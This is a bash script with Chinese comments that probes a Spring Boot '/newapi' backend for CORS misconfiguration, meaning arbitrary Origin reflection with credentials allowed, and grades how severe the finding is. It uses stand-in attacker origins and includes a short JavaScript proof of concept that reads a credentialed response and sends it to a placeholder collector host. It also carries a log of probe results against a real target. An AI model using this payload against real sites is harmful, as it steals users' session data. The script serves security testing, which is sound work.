#!/usr/bin/env bash
# /newapi/* 型 Spring Boot 后端「任意 Origin 反射 + ACAC:true」取证脚本
# 用法: ./newapi_cors_reflect_probe.sh https://<target> [path]
#      默认 path=/newapi/help/listAll（匿名可访问的列表接口）
set -u
T="${1:?usage: $0 https://<target> [path]}"
P="${2:-/newapi/help/listAll}"
U="${T%/}${P}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -s -k --noproxy '*' -A "$UA" --max-time 20)

hdr() { tr -d '\r' | grep -iE '^(HTTP/|access-control-|vary:|content-type|set-cookie:)'; }

echo "[*] 1) 任意 Origin 反射 —— GET $U"
"${C[@]}" -H 'Origin: https://evil.example' -D hdr_r1.txt -o body_r1.bin "$U"
hdr < hdr_r1.txt
echo "[*] body bytes: $(wc -c < body_r1.bin)"

echo
echo "[*] 2) 换第二个 Origin —— 证明是任意反射而非白名单命中"
"${C[@]}" -H 'Origin: https://attacker.test' -D hdr_r2.txt -o /dev/null "$U"
hdr < hdr_r2.txt

echo
echo "[*] 3) 对照：不带 Origin"
"${C[@]}" -D hdr_r0.txt -o /dev/null "$U"
hdr < hdr_r0.txt

echo
echo "[*] 4) 预检：跨域 POST 是否放行"
"${C[@]}" -X OPTIONS \
  -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: authorization,content-type' \
  -D hdr_opt.txt -o /dev/null "${T%/}/newapi/common/user/login"
hdr < hdr_opt.txt

echo
echo '[*] 阳性判据：两个响应头同时出现且 ACAO 与传入 Origin 逐字节一致'
echo '      access-control-allow-origin: https://evil.example   (不是 *)'
echo '      access-control-allow-credentials: true'
echo '    无 Origin 时若变成 ACAO:* + ACAC:true，属无条件放开（浏览器按 * 处理，不接受凭据）'
echo
echo '[*] 定级（关键）：'
echo '    升级为 high/medium 需要「依靠 Cookie/Session 鉴权的敏感接口 + Cookie SameSite=None; Secure」。'
echo '    若 API 只认 Authorization: Bearer（本例），浏览器不会为跨站请求自动带该头，'
echo '    实际可利用性受限，记为 low 的配置缺陷；但一旦后续发现 Cookie 认证面，此配错即可直接跨站读取。'
echo
echo '[*] 浏览器侧验证（存在 Cookie 会话时才有效，放到任意可控 origin）：'
cat <<'HTML'
<script>
fetch('https://<target>/newapi/<sensitive>', {credentials:'include'})
  .then(r => r.text())
  .then(t => location = 'https://<collector>/?d=' + encodeURIComponent(t));
</script>
HTML

# ---- 实测记录（2026-11-10，匿名、零凭据）----
# GET /newapi/help/listAll   Origin: https://evil.example
#   HTTP/2 200
#   access-control-allow-credentials: true
#   access-control-allow-origin: https://evil.example
#   vary: Access-Control-Request-Method
#
# OPTIONS /newapi/common/user/login  Origin: https://evil.example  ACRM: POST
#   HTTP/2 200
#   access-control-allow-credentials: true
#   access-control-allow-methods: POST
#   access-control-allow-origin: https://evil.example
